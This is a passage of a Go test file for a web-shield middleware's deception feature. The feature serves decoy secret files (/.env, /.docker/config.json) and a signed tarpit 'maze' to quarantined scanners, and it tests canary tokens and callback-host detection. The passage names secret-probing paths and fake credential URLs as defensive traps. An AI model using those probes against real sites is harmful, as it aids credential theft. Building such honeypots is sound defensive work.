package redmeshield

// Follow-up pages and the reports that tie addresses together. Pure in-process: no sockets are opened. Responses
// are written to an in-memory recorder, time is a clock the tests set (the wait between two pieces of a slow
// download is a function the tests replace), and the rule server is a stubbed transport that signs its answers with
// a made-up pairing secret. Every name, word, host and address in these tests is made up.

import (
	"context"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"reflect"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"
)

type mazeVectors struct {
	Seed    string         `json:"seed"`
	URL     string         `json:"url"`
	IP      string         `json:"ip"`
	OtherIP string         `json:"other_ip"`
	Wall    int64          `json:"wall"`
	Section map[string]any `json:"section"`
	Chain   map[string]any `json:"chain"`
	Expect  struct {
		Prefix    string `json:"prefix"`
		Orig      string `json:"orig"`
		OtherOrig string `json:"other_orig"`
		Pages     []struct {
			Stack  string `json:"stack"`
			Stream bool   `json:"stream"`
			Layer  int    `json:"layer"`
			Cur    int    `json:"cur"`
			Token  string `json:"token"`
			CT     string `json:"ct"`
			Body   string `json:"body"`
			Drip   *struct {
				Total   int    `json:"total"`
				BPS     int    `json:"bps"`
				MS      int    `json:"ms"`
				HeadHex string `json:"head_hex"`
			} `json:"drip"`
			Disposition string `json:"disposition"`
		} `json:"pages"`
		Decoys map[string]string `json:"decoys"`
		Canary struct {
			First  map[string]string `json:"first"`
			Second map[string]string `json:"second"`
		} `json:"canary"`
		Callback [][]any `json:"callback"`
	} `json:"expect"`
}

var (
	mazeV     mazeVectors
	mazeVOnce sync.Once
	mazeLink  = regexp.MustCompile(`/[a-z]+/[a-z]+/[0-9a-f]{47}(?:/[a-z0-9_.-]+)?`)
)

func loadMazeVectors(t testing.TB) *mazeVectors {
	mazeVOnce.Do(func() {
		raw, err := os.ReadFile("../tests/maze_vectors.json")
		if err != nil {
			t.Fatal(err)
		}
		if err := json.Unmarshal(raw, &mazeV); err != nil {
			t.Fatal(err)
		}
	})
	return &mazeV
}

// section returns a deep copy of the shared section with the given keys replaced.
func (v *mazeVectors) section(over map[string]any) map[string]any {
	raw, _ := json.Marshal(v.Section)
	var out map[string]any
	_ = json.Unmarshal(raw, &out)
	for k, x := range over {
		out[k] = x
	}
	return out
}

type mazeClock struct {
	wall int64
	now  time.Duration
}

// mazeEngine returns an engine with the section in force the way a signed policy puts it there, a fixed time and a
// clock the test moves.
func mazeEngine(t testing.TB, o Options, section map[string]any, local, stack string, chain map[string]any) (*Shield, *mazeClock) {
	v := loadMazeVectors(t)
	if o.Seed == "" {
		o.Seed = v.Seed
	}
	if o.URL == "" {
		o.URL = v.URL
	}
	sh := NewWithOptions(o)
	c := &mazeClock{wall: v.Wall, now: time.Second}
	sh.mzWall = func() int64 { return c.wall }
	sh.mzClock = func() time.Duration { return c.now }
	if section == nil {
		section = v.section(nil)
	}
	if why := sh.mazeTry(section, local, stack, chain); why != "" {
		t.Fatalf("section refused: %s", why)
	}
	return sh, c
}

func mazePrefix(sh *Shield) string {
	if m := sh.maze.Load(); m != nil {
		return m.prefix
	}
	return ""
}

type mazeReq struct {
	ip, method, query string
	headers           map[string]string
	noStream          bool
}

// mazeGet decides one request the way the middleware does. code 0 = the request goes to the application.
func mazeGet(sh *Shield, path string, q mazeReq) decision {
	if q.ip == "" {
		q.ip = mazeV.IP
	}
	peer := q.ip
	if q.ip == "none" {
		peer = "45.255.255.1"
	}
	r := mkReq(peer, path, q.query, q.headers)
	if q.ip == "none" {
		r.RemoteAddr = "not an address"
	}
	if q.method != "" {
		r.Method = q.method
	}
	if q.noStream {
		// What an integration that cannot write a response piece by piece would get: the gate, without streaming.
		m := sh.maze.Load()
		ip, scope := sh.ResolveClient(r)
		return sh.mazeGate(m, r, strings.ToLower(path), ip, scope, ip.String(), false, false, false)
	}
	d, _, _ := sh.decide(r)
	if d.drip != nil && d.drip.held {
		sh.mz.active.Add(-1) // decided, never written: nothing is in progress
		d.drip.held = false
	}
	return d
}

func mazeLinks(body []byte, prefix string) []string {
	var out []string
	seen := map[string]bool{}
	for _, m := range mazeLink.FindAllString(string(body), -1) {
		if strings.HasPrefix(m, prefix) && !seen[m] {
			seen[m] = true
			out = append(out, m)
		}
	}
	return out
}

// mazeEnter returns the link a decoy carries for ip (which is quarantined by asking for the decoy).
func mazeEnter(sh *Shield, ip string) string {
	l := mazeLinks(mazeGet(sh, "/.env", mazeReq{ip: ip}).body, mazePrefix(sh))
	if len(l) == 0 {
		return ""
	}
	return l[0]
}

// mazeWalk follows links breadth-first from start, n pages.
func mazeWalk(sh *Shield, c *mazeClock, start string, n int, ip string) []decision {
	queue, seen, pages := []string{start}, map[string]bool{start: true}, []decision{}
	for len(queue) > 0 && len(pages) < n {
		if c != nil {
			c.now += 2100 * time.Millisecond
		}
		d := mazeGet(sh, queue[0], mazeReq{ip: ip})
		queue = queue[1:]
		pages = append(pages, d)
		if d.code != 200 {
			continue
		}
		for _, l := range mazeLinks(d.body, mazePrefix(sh)) {
			if !seen[l] {
				seen[l] = true
				queue = append(queue, l)
			}
		}
	}
	return pages
}

func mazeTok(sh *Shield, layer, cur int, ip, sid string, t int64) string {
	if ip == "" {
		ip = mazeV.IP
	}
	if sid == "" {
		sid = "ab12cd34"
	}
	if t == 0 {
		t = mazeV.Wall - 7200 // signed longer ago than a quarantine lasts: only the local quarantine counts
	}
	return sh.mazeToken(t, sh.orig(ip), sid, layer, cur)
}

func mazeHold(sh *Shield, ip string) {
	a, _ := netip.ParseAddr(ip)
	sh.mu.Lock()
	sh.quarantine[a] = time.Now().Add(10 * time.Minute)
	sh.mu.Unlock()
}

func mazeQuarantine(sh *Shield, ip string) bool {
	a, _ := netip.ParseAddr(ip)
	return sh.quarantineAddr(a, netip.Addr{}, 0)
}

func TestMazeVectorsEveryPageByteForByte(t *testing.T) {
	v := loadMazeVectors(t)
	for _, stack := range []string{"node", "python", "go"} {
		for _, stream := range []bool{false, true} {
			sh, c := mazeEngine(t, Options{}, nil, "on", stack, nil)
			if mazePrefix(sh) != v.Expect.Prefix || sh.orig(v.IP) != v.Expect.Orig || sh.orig(v.OtherIP) != v.Expect.OtherOrig {
				t.Fatalf("prefix %q, marks %q %q", mazePrefix(sh), sh.orig(v.IP), sh.orig(v.OtherIP))
			}
			mazeQuarantine(sh, v.IP)
			n := 0
			for _, p := range v.Expect.Pages {
				if p.Stack != stack || p.Stream != stream {
					continue
				}
				n++
				c.now += 61 * time.Second
				if got := mazeTok(sh, p.Layer, p.Cur, "", "", 0); got != p.Token {
					t.Fatalf("token %s, want %s", got, p.Token)
				}
				d := mazeGet(sh, v.Expect.Prefix+p.Token, mazeReq{noStream: !stream})
				if d.code != 200 || d.ct != p.CT {
					t.Fatalf("%s %v layer %d cursor %d: %d %q", stack, stream, p.Layer, p.Cur, d.code, d.ct)
				}
				if p.Drip != nil {
					if d.drip == nil || d.drip.total != p.Drip.Total || d.drip.bps != p.Drip.BPS || d.drip.ms != p.Drip.MS {
						t.Fatalf("%s layer %d cursor %d: slow download %+v, want %+v", stack, p.Layer, p.Cur, d.drip, *p.Drip)
					}
					if got := hex.EncodeToString(newMazeRng(d.drip.seed).take(70)); got != p.Drip.HeadHex {
						t.Fatalf("slow download bytes %s", got)
					}
					if got := d.hdr[len(d.hdr)-1]; got != [2]string{"Content-Disposition", p.Disposition} {
						t.Fatalf("disposition %v", got)
					}
				} else if string(d.body) != p.Body {
					t.Fatalf("%s %v layer %d cursor %d:\n%s\nwant\n%s", stack, stream, p.Layer, p.Cur, d.body, p.Body)
				}
			}
			if n < 20 {
				t.Fatalf("only %d pages for %s %v", n, stack, stream)
			}
		}
	}
}

func TestMazeVectorsTheLineADecoyGets(t *testing.T) {
	v := loadMazeVectors(t)
	for path, body := range v.Expect.Decoys {
		sh, _ := mazeEngine(t, Options{}, nil, "on", "node", nil)
		if got := string(mazeGet(sh, path, mazeReq{}).body); got != body {
			t.Errorf("%s:\n%s\nwant\n%s", path, got, body)
		}
	}
	if strings.Contains(v.Expect.Decoys["/.git/head"], v.Expect.Prefix) || strings.Contains(v.Expect.Decoys["/.docker/config.json"], v.Expect.Prefix) {
		t.Fatal("a decoy that is not line-oriented text got a line")
	}
}

func TestMazeVectorsBothCanaryForms(t *testing.T) {
	v := loadMazeVectors(t)
	plain := NewWithOptions(Options{Seed: v.Seed})
	tied, _ := mazeEngine(t, Options{}, nil, "on", "node", v.Chain)
	c := v.Expect.Canary
	for _, x := range [][2]string{
		{plain.MintCanary(v.IP, "/.env"), c.First["decoy"]}, {plain.MintCanary(v.IP, "dlp"), c.First["dlp"]},
		{tied.MintCanary(v.IP, "/.env"), c.Second["decoy"]}, {tied.MintCanary(v.IP, "dlp"), c.Second["dlp"]}, {tied.canaryFor(v.IP, "2", "abc"), c.Second["maze"]},
	} {
		if x[0] != x[1] {
			t.Fatalf("canary %s, want %s", x[0], x[1])
		}
	}
	in := func(sh *Shield, tok string) string {
		n := canaryMaxWindows
		return sh.canaryIn(tok, &n)
	}
	// Every form is recognised by every engine with the seed, whatever is in force there.
	for _, eng := range []*Shield{plain, tied, NewWithOptions(Options{Seed: v.Seed})} {
		if got := in(eng, c.First["decoy"]); len(got) != 12 {
			t.Fatalf("first form: %q", got)
		}
		if got := in(eng, c.Second["decoy"]); got != v.Expect.Orig+c.Second["decoy"][13:17]+"o" {
			t.Fatalf("second form: %q", got)
		}
		for tok, tag := range map[string]string{c.First["dlp"]: "d", c.Second["dlp"]: "p", c.Second["maze"]: "z"} {
			if got := in(eng, tok); len(got) != 13 || got[12:] != tag {
				t.Fatalf("%s: %q, want tag %s", tok, got, tag)
			}
		}
		for _, tok := range []string{c.First["decoy"], c.Second["decoy"], c.Second["maze"]} {
			if !eng.VerifyCanary("Bearer " + tok) {
				t.Fatalf("not recognised: %s", tok)
			}
		}
	}
	bad := c.Second["decoy"][:len(c.Second["decoy"])-1] + "0"
	if strings.HasSuffix(c.Second["decoy"], "0") {
		bad = c.Second["decoy"][:len(c.Second["decoy"])-1] + "1"
	}
	if in(plain, bad) != "" || NewWithOptions(Options{Seed: v.Seed + "x"}).VerifyCanary(c.Second["decoy"]) {
		t.Fatal("a changed canary, or one of another installation, was recognised")
	}
}

func mazeSuffixes(v *mazeVectors) []string {
	var out []string
	for _, s := range v.Chain["oast"].([]any) {
		out = append(out, s.(string))
	}
	return out
}

func TestMazeVectorsCallBackHosts(t *testing.T) {
	v := loadMazeVectors(t)
	for _, c := range v.Expect.Callback {
		h, k := CallbackHost(c[0].(string), c[1].(string), mazeSuffixes(v))
		want, _ := c[2].(map[string]any)
		if want == nil {
			if h != "" || k != "" {
				t.Errorf("%v?%v: found %s (%s)", c[0], c[1], h, k)
			}
		} else if h != want["h"] || k != want["k"] {
			t.Errorf("%v?%v: %q %q, want %v", c[0], c[1], h, k, want)
		}
	}
}

func TestMazeOffByDefaultAndADecoyIsTheSameBytes(t *testing.T) {
	v := loadMazeVectors(t)
	if PolicyCaps() != "p2;fleet1;dlp1;maze1;chain1" {
		t.Fatalf("caps %q", PolicyCaps())
	}
	want := mazeGet(NewWithOptions(Options{Seed: v.Seed}), "/.env", mazeReq{})
	same := func(name string, got decision) {
		t.Helper()
		if !reflect.DeepEqual(got, want) {
			t.Fatalf("%s: the decoy differs:\n%s", name, got.body)
		}
	}
	// Switched on locally, no policy: nothing changes.
	local := NewWithOptions(Options{Seed: v.Seed, Maze: "on"})
	same("no policy", mazeGet(local, "/.env", mazeReq{}))
	if local.Stats().Maze.Mode != "off" {
		t.Fatal("in force without a policy")
	}
	// A section arrives, the local switch is off: nothing changes, and no path is claimed.
	off, _ := mazeEngine(t, Options{}, nil, "off", "go", nil)
	if off.maze.Load() != nil {
		t.Fatal("in force with the local switch off")
	}
	same("local switch off", mazeGet(off, "/.env", mazeReq{}))
	if d := mazeGet(off, v.Expect.Prefix+mazeTok(off, 1, 0, "", "", 0), mazeReq{}); d.code != 403 {
		t.Fatalf("a quarantined address gets the ordinary refusal, got %d", d.code)
	}
	// In force: the decoy carries one more line, and the rest of it is the same bytes.
	on, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	got := mazeGet(on, "/.env", mazeReq{}).body
	if !strings.HasPrefix(string(got), string(want.body)) || !regexp.MustCompile(`^[A-Z]+_[A-Z]+_URL=/[a-z]+/[a-z]+/[0-9a-f]{47}\n$`).Match(got[len(want.body):]) {
		t.Fatalf("decoy with the link:\n%s", got)
	}
	// Withdrawn: back to the same bytes.
	gone, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	gone.maze.Store(nil)
	same("withdrawn", mazeGet(gone, "/.env", mazeReq{}))
}

func TestMazeLowerModeWinsAndLimitsAreTheLowestOfLocalPolicyAndFixedMaximum(t *testing.T) {
	v := loadMazeVectors(t)
	mode := func(local string, over map[string]any) string {
		sh, _ := mazeEngine(t, Options{}, v.section(over), local, "go", nil)
		return sh.Stats().Maze.Mode
	}
	if mode("observe", nil) != "observe" || mode("on", map[string]any{"mode": "observe"}) != "observe" || mode("bogus", nil) != "off" {
		t.Fatal("the lower mode did not win")
	}
	lim := func(local map[string]int, policy map[string]any) map[string]int64 {
		sh, _ := mazeEngine(t, Options{MazeLimits: local}, v.section(map[string]any{"limits": policy}), "on", "go", nil)
		return sh.Stats().Maze.Limits
	}
	defaults := map[string]int64{"conc": 8, "per_ip_min": 30, "global_min": 600, "max_bytes": 65536, "drip_ms": 20000, "drip_bps": 512, "session_reqs": 400}
	if got := lim(nil, map[string]any{}); !reflect.DeepEqual(got, defaults) {
		t.Fatalf("defaults %v", got)
	}
	// A policy cannot raise what the operator has (here: the defaults).
	top := map[string]any{"conc": 64.0, "per_ip_min": 120.0, "global_min": 6000.0, "max_bytes": 262144.0, "drip_ms": 60000.0, "drip_bps": 2048.0, "session_reqs": 2000.0}
	if got := lim(nil, top); !reflect.DeepEqual(got, defaults) {
		t.Fatalf("a policy raised a limit: %v", got)
	}
	// The operator raises a limit: the policy value counts up to it; the fixed maximum is the end of it.
	for _, c := range []struct {
		local  map[string]int
		policy map[string]any
		name   string
		want   int64
	}{
		{map[string]int{"conc": 9999}, map[string]any{"conc": 9999.0}, "conc", 64},
		{map[string]int{"conc": 32}, map[string]any{"conc": 64.0}, "conc", 32},
		{map[string]int{"per_ip_min": 100}, map[string]any{"per_ip_min": 60.0}, "per_ip_min", 60},
		{nil, map[string]any{"conc": 1.0}, "conc", 1},
		{nil, map[string]any{"max_bytes": 1024.0}, "max_bytes", 1024},
		{map[string]int{"conc": -4}, map[string]any{}, "conc", 8},
	} {
		if got := lim(c.local, c.policy)[c.name]; got != c.want {
			t.Errorf("%v / %v: %s = %d, want %d", c.local, c.policy, c.name, got, c.want)
		}
	}
}

func TestMazeACentralAddressOnlyOnTheConnectedRuleServer(t *testing.T) {
	v := loadMazeVectors(t)
	all := v.Section["central"].([]any)
	for base, want := range map[string][]string{
		"https://rules.example":     {all[0].(string), all[2].(string)},
		"https://other.example":     {all[1].(string)},
		"https://elsewhere.example": {},
		"http://rules.example":      {}, // never over plain http
	} {
		sh, _ := mazeEngine(t, Options{URL: base}, nil, "on", "node", nil)
		if got := sh.maze.Load().central; !reflect.DeepEqual(got, want) {
			t.Errorf("%s: %v, want %v", base, got, want)
		}
	}
	// Without one, the field is filled like a canary address: nothing of the policy's is put into the page.
	none, _ := mazeEngine(t, Options{URL: "https://elsewhere.example"}, nil, "on", "node", nil)
	mazeQuarantine(none, v.IP)
	for _, p := range v.Expect.Pages {
		if p.Stack == "node" && !p.Stream && p.Layer == 3 && strings.Contains(p.Body, "ZZ_HOOK=") {
			page := string(mazeGet(none, mazePrefix(none)+mazeTok(none, 3, p.Cur, "", "", 0), mazeReq{}).body)
			if !regexp.MustCompile(`ZZ_HOOK=[a-z]+://[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal`).MatchString(page) || strings.Contains(page, ".example") {
				t.Fatalf("page:\n%s", page)
			}
			return
		}
	}
	t.Fatal("no page with a central field in the vectors")
}

func TestMazeTheWayIn(t *testing.T) {
	v := loadMazeVectors(t)
	sh, c := mazeEngine(t, Options{}, nil, "on", "go", nil)
	link := mazeEnter(sh, v.IP)
	if sh.Stats().Quarantine.IPs != 1 || link == "" {
		t.Fatalf("no link, or not quarantined: %q", link)
	}
	pages := mazeWalk(sh, c, link, 25, v.IP)
	if len(pages) != 25 {
		t.Fatalf("the pages stop after %d", len(pages))
	}
	for _, p := range pages {
		if p.code != 200 || !reflect.DeepEqual(p.hdr[:4], mazeHeaders) {
			t.Fatalf("page %d %v", p.code, p.hdr)
		}
	}
	if st := sh.Stats().Maze; st.Served != 25 || st.Sessions != 1 || st.Bytes < 500 {
		t.Fatalf("%+v", st)
	}
	formats := map[string]bool{}
	for i := 0; i < 12; i++ {
		ip := fmt.Sprintf("45.40.0.%d", i+1)
		for _, p := range mazeWalk(sh, c, mazeEnter(sh, ip), 6, ip) {
			formats[p.ct] = true
		}
	}
	if len(formats) < 4 {
		t.Fatalf("formats %v", formats)
	}
	// Anything else this address asks for: the ordinary refusal, as before.
	for _, path := range []string{"/account", mazePrefix(sh), mazePrefix(sh) + "index.html"} {
		if d := mazeGet(sh, path, mazeReq{}); d.code != 403 {
			t.Fatalf("%s: %d", path, d.code)
		}
	}
}

func TestMazeALinkThatDoesNotVerifyLeavesNoTrace(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	prefix := mazePrefix(sh)
	good := prefix + mazeTok(sh, 1, 0, "", "", 0)
	flip := func(s string, at int) string {
		c := byte('0')
		if s[at] == '0' {
			c = '1'
		}
		return s[:at] + string(c) + s[at+1:]
	}
	bad := []string{
		flip(good, len(good)-1), flip(good, len(prefix)+3),
		good + "0", good + "/", good + "/a/b", good + "/" + strings.Repeat("a", 41), good + "/a?b", good[:len(good)-1],
		prefix + strings.Repeat("0", 47), prefix + strings.Repeat("z", 47),
		prefix + mazeTok(NewWithOptions(Options{Seed: "another-seed-0123456789abcdef"}), 1, 0, "", "", 0),
	}
	for _, path := range bad {
		if d := mazeGet(sh, path, mazeReq{ip: v.OtherIP}); d.code != 0 {
			t.Errorf("%s: answered with %d", path, d.code)
		}
	}
	st := sh.Stats()
	if st.Maze.Served+st.Maze.RefusedCap+st.Maze.Observed+st.Maze.Rotations+st.Blocked+int64(st.Quarantine.IPs) != 0 {
		t.Fatalf("a trace: %+v", st.Maze)
	}
	// The same paths through the middleware: the application is called, nothing is added to the response.
	for _, path := range bad[:3] {
		called := false
		w := httptest.NewRecorder()
		sh.Middleware(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			called = true
			w.WriteHeader(http.StatusNotFound)
		})).ServeHTTP(w, mkReq(v.OtherIP, path, "", nil))
		if !called || w.Code != 404 || len(w.Header()) != 0 {
			t.Fatalf("%s: called %v, %d, headers %v", path, called, w.Code, w.Header())
		}
	}
	mazeQuarantine(sh, v.IP)
	if d := mazeGet(sh, bad[0], mazeReq{}); d.code != 403 || sh.Stats().Maze.RefusedCap != 0 {
		t.Fatalf("a quarantined address with a bad link: %d", d.code)
	}
}

func TestMazeAValidLinkFromAnAddressThatIsNotQuarantined(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	link := mazePrefix(sh) + mazeTok(sh, 1, 0, v.OtherIP, "", 0)
	for i := 0; i < 5; i++ {
		if d := mazeGet(sh, link, mazeReq{ip: v.OtherIP}); d.code != 0 {
			t.Fatalf("answered with %d", d.code)
		}
	}
	if st := sh.Stats(); st.Quarantine.IPs != 0 || st.Maze.Served != 0 || st.Maze.Rotations != 0 {
		t.Fatalf("%+v", st.Maze)
	}
	if d := mazeGet(sh, "/account", mazeReq{ip: v.OtherIP}); d.code != 0 {
		t.Fatal("the address was refused elsewhere")
	}
}

func TestMazeAWorkerWithoutTheQuarantineNeedsSignatureAddressAndAgeTogether(t *testing.T) {
	v := loadMazeVectors(t)
	b, cb := mazeEngine(t, Options{}, nil, "on", "go", nil)
	prefix := mazePrefix(b)
	good := prefix + b.mazeToken(v.Wall, b.orig(v.IP), "ab12cd34", 1, 0)
	flip := "0"
	if strings.HasSuffix(good, "0") {
		flip = "1"
	}
	other := NewWithOptions(Options{Seed: "another-seed-0123456789abcdef"})
	for name, link := range map[string]string{
		"one character of the signature differs": good[:len(good)-1] + flip,
		"signed by an engine with another seed":  prefix + other.mazeToken(v.Wall, other.orig(v.IP), "ab12cd34", 1, 0),
		"signed for another address":             prefix + b.mazeToken(v.Wall, b.orig(v.OtherIP), "ab12cd34", 1, 0),
		"older than a quarantine lasts":          prefix + b.mazeToken(v.Wall-1800, b.orig(v.IP), "ab12cd34", 1, 0),
	} {
		if d := mazeGet(b, link, mazeReq{}); d.code != 0 {
			t.Errorf("%s: answered with %d", name, d.code)
		}
	}
	if st := b.Stats(); st.Maze.Served != 0 || st.Quarantine.IPs != 0 || st.Blocked != 0 {
		t.Fatalf("something was answered, quarantined or refused: %+v", st.Maze)
	}
	// All three fit: a page. The links in it carry the time of the first one, so following them renews nothing.
	page := mazeGet(b, good, mazeReq{})
	if page.code != 200 {
		t.Fatalf("the good link: %d", page.code)
	}
	var inner []string
	for _, l := range mazeLinks(page.body, prefix) {
		if l != good {
			inner = append(inner, l)
		}
	}
	if len(inner) == 0 {
		t.Fatal("no links in the page")
	}
	cb.now += 2100 * time.Millisecond
	if d := mazeGet(b, inner[0], mazeReq{}); d.code != 200 {
		t.Fatalf("a link of the page: %d", d.code)
	}
	cb.wall = v.Wall + 1800
	for _, l := range inner {
		if d := mazeGet(b, l, mazeReq{}); d.code != 0 {
			t.Errorf("a link of the page after the quarantine ended: %d", d.code)
		}
	}
	if d := mazeGet(b, "/account", mazeReq{}); d.code != 0 || b.Stats().Quarantine.IPs != 0 {
		t.Fatal("something else changed for this address")
	}
}

func TestMazeAnotherWorkerWithTheSameSeed(t *testing.T) {
	v := loadMazeVectors(t)
	a, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	b, cb := mazeEngine(t, Options{}, nil, "on", "go", nil)
	link := mazeEnter(a, v.IP)
	// Worker B never saw the decoy request. The link is this address's own and was signed a moment ago.
	if d := mazeGet(b, link, mazeReq{}); d.code != 200 {
		t.Fatalf("worker B: %d", d.code)
	}
	if b.Stats().Quarantine.IPs != 0 {
		t.Fatal("following a link quarantined somebody")
	}
	if d := mazeGet(b, "/account", mazeReq{}); d.code != 0 {
		t.Fatal("something else changed for this address on this worker")
	}
	if d := mazeGet(b, link, mazeReq{ip: v.OtherIP}); d.code != 0 || b.Stats().Maze.Rotations != 1 {
		t.Fatalf("another address: %d, rotations %d", d.code, b.Stats().Maze.Rotations)
	}
	// When the quarantine has run out (30 minutes by default), so has this.
	cb.wall = v.Wall + 1799
	if d := mazeGet(b, link, mazeReq{}); d.code != 200 {
		t.Fatal("one second before the quarantine ends")
	}
	cb.wall = v.Wall + 1800
	if d := mazeGet(b, link, mazeReq{}); d.code != 0 {
		t.Fatal("after the quarantine ended")
	}
	for _, c := range []struct {
		o     Options
		lasts int64
	}{{Options{QuarantineTTL: time.Minute}, 60}, {Options{QuarantineEscalate: true}, 120}} {
		sh, cl := mazeEngine(t, c.o, nil, "on", "go", nil)
		cl.wall = v.Wall + c.lasts - 1
		if d := mazeGet(sh, link, mazeReq{}); d.code != 200 {
			t.Fatalf("%+v: one second before", c.lasts)
		}
		cl.wall = v.Wall + c.lasts
		if d := mazeGet(sh, link, mazeReq{}); d.code != 0 {
			t.Fatalf("%+v: after", c.lasts)
		}
	}
	foreign, _ := mazeEngine(t, Options{Seed: "another-seed-0123456789abcdef"}, nil, "on", "go", nil)
	if d := mazeGet(foreign, link, mazeReq{}); d.code != 0 {
		t.Fatal("an engine with another seed answered the link")
	}
}

func TestMazeADecoyCarriesTheLinkOnlyForAnAddressQuarantinedAtThatMoment(t *testing.T) {
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	// 64 addresses of one /24 are quarantined; the 65th gets the decoy, is not quarantined, and gets no link.
	for i := 1; i <= 64; i++ {
		if !strings.Contains(string(mazeGet(sh, "/.env", mazeReq{ip: fmt.Sprintf("45.50.0.%d", i)}).body), mazePrefix(sh)) {
			t.Fatalf("address %d got no link", i)
		}
	}
	d := mazeGet(sh, "/.env", mazeReq{ip: "45.50.0.65"})
	if d.code != 200 || strings.Contains(string(d.body), mazePrefix(sh)) || sh.Stats().Quarantine.IPs != 64 {
		t.Fatalf("%d, quarantined %d:\n%s", d.code, sh.Stats().Quarantine.IPs, d.body)
	}
}

func TestMazeCrawlersAllowListIsProtectedPrivateAddressesAndTheQAToken(t *testing.T) {
	v := loadMazeVectors(t)
	const crawler = "66.249.66.1"
	page := func(sh *Shield, ip string, q mazeReq) decision {
		q.ip = ip
		tokIP := ip
		if ip == "none" {
			tokIP = ""
		}
		return mazeGet(sh, mazePrefix(sh)+sh.mazeToken(v.Wall-7200, sh.orig(tokIP), "ab12cd34", 1, 0), q)
	}
	// A known crawler, even if it were in the quarantine table.
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	if sh.CrawlerOf(crawler) == "" || mazeQuarantine(sh, crawler) {
		t.Fatal("the test address is not a known crawler, or a crawler was quarantined")
	}
	mazeHold(sh, crawler)
	if d := page(sh, crawler, mazeReq{}); d.code != 0 || sh.Stats().Crawlers.ByRule["maze"] != 1 || sh.Stats().Maze.Served != 0 {
		t.Fatalf("crawler: %d %+v", d.code, sh.Stats().Crawlers.ByRule)
	}
	// The allow-list.
	sh, _ = mazeEngine(t, Options{AllowIPs: []string{v.IP}}, nil, "on", "go", nil)
	mazeHold(sh, v.IP)
	if d := page(sh, v.IP, mazeReq{}); d.code != 0 || sh.Stats().Allowlisted != 2 {
		t.Fatalf("allow-list: %d, counted %d", d.code, sh.Stats().Allowlisted)
	}
	// IsProtected.
	sh, _ = mazeEngine(t, Options{IsProtected: func(r *http.Request) bool { return r.Header.Get("X-User") == "paying" }}, nil, "on", "go", nil)
	mazeQuarantine(sh, v.IP)
	if d := page(sh, v.IP, mazeReq{headers: map[string]string{"X-User": "paying"}}); d.code != 0 || sh.Stats().ProtectedHits != 2 {
		t.Fatalf("protected: %d, counted %d", d.code, sh.Stats().ProtectedHits)
	}
	if d := page(sh, v.IP, mazeReq{}); d.code != 200 {
		t.Fatalf("not protected: %d", d.code)
	}
	// Private and loopback addresses, and a request without an address.
	for _, ip := range []string{"10.1.2.3", "127.0.0.1", "192.168.1.9", "::1", "fd00::1", "none"} {
		sh, _ = mazeEngine(t, Options{}, nil, "on", "go", nil)
		if ip != "none" {
			mazeHold(sh, ip)
		}
		if d := page(sh, ip, mazeReq{}); d.code != 0 || sh.Stats().Maze.Served != 0 {
			t.Fatalf("%s: %d", ip, d.code)
		}
	}
	// The QA token: the decoy it gets has no link, and a link is not answered.
	sh, _ = mazeEngine(t, Options{TestToken: "qa-token-0123456789abcdef"}, nil, "on", "go", nil)
	qa := map[string]string{"X-Redme-Shield-Test": "qa-token-0123456789abcdef"}
	if strings.Contains(string(mazeGet(sh, "/.env", mazeReq{headers: qa}).body), mazePrefix(sh)) {
		t.Fatal("the decoy of a QA request carries a link")
	}
	mazeQuarantine(sh, v.IP)
	if d := page(sh, v.IP, mazeReq{headers: qa}); d.code != 403 || sh.Stats().Maze.Served != 0 {
		t.Fatalf("QA: %d (the QA request sees the quarantine, not a page)", d.code)
	}
}

func TestMazeANarrowedQuarantineGetsNoLinkAndNoPage(t *testing.T) {
	v := loadMazeVectors(t)
	sh, _ := mazeEngine(t, Options{}, nil, "on", "go", nil)
	behind := func(client string) mazeReq { return mazeReq{headers: map[string]string{"X-Forwarded-For": client}} }
	d := mazeGet(sh, "/.env", behind("198.51.100.9"))
	if strings.Contains(string(d.body), mazePrefix(sh)) || sh.Stats().Quarantine.Scoped != 1 {
		t.Fatalf("a link in the decoy of a narrowed quarantine (scoped %d)", sh.Stats().Quarantine.Scoped)
	}
	link := mazePrefix(sh) + mazeTok(sh, 1, 0, "", "", 0)
	if d := mazeGet(sh, link, behind("198.51.100.9")); d.code != 403 {
		t.Fatalf("the narrowed client: %d", d.code)
	}
	if d := mazeGet(sh, link, behind("198.51.100.10")); d.code != 0 {
		t.Fatalf("another client behind the same address was touched: %d", d.code)
	}
	// Even with the bare address quarantined as well, a request that carries a forwarded client is not answered.
	mazeQuarantine(sh, v.IP)
	if d := mazeGet(sh, link, behind("198.51.100.10")); d.code != 403 || sh.Stats().Maze.Served != 0 {
		t.Fatalf("%d", d.code)
	}
	// QuarantineScope "ip+ua" switches the feature off as a whole.
	h := newRuleServer(Options{Seed: v.Seed, Maze: "on", QuarantineScope: "ip+ua"})
	if h.sh.Stats().Maze.Enabled || strings.Contains(h.sh.caps, "maze1") {
		t.Fatalf("caps %q", h.sh.caps)
	}
}

func TestMazeObserveCountsAndDoesNotAnswer(t *testing.T) {
	v := loadMazeVectors(t)
	for i, c := range []struct {
		o     Options
		local string
		over  map[string]any
		want  int
	}{
		{Options{}, "observe", nil, 403}, {Options{}, "on", map[string]any{"mode": "observe"}, 403},
		{Options{Mode: "observe"}, "on", nil, 0}, {Options{MirageMode: "observe"}, "on", nil, 403},
	} {
		sh, _ := mazeEngine(t, c.o, v.section(c.over), c.local, "go", nil)
		mazeQuarantine(sh, v.IP)
		d := mazeGet(sh, mazePrefix(sh)+mazeTok(sh, 1, 0, "", "", 0), mazeReq{})
		if d.code != c.want || sh.Stats().Maze.Observed != 1 || sh.Stats().Maze.Served != 0 {
			t.Errorf("case %d: %d, %+v", i, d.code, sh.Stats().Maze)
		}
	}
	// The decoy carries the link in observe as well: otherwise there would be nothing to count.
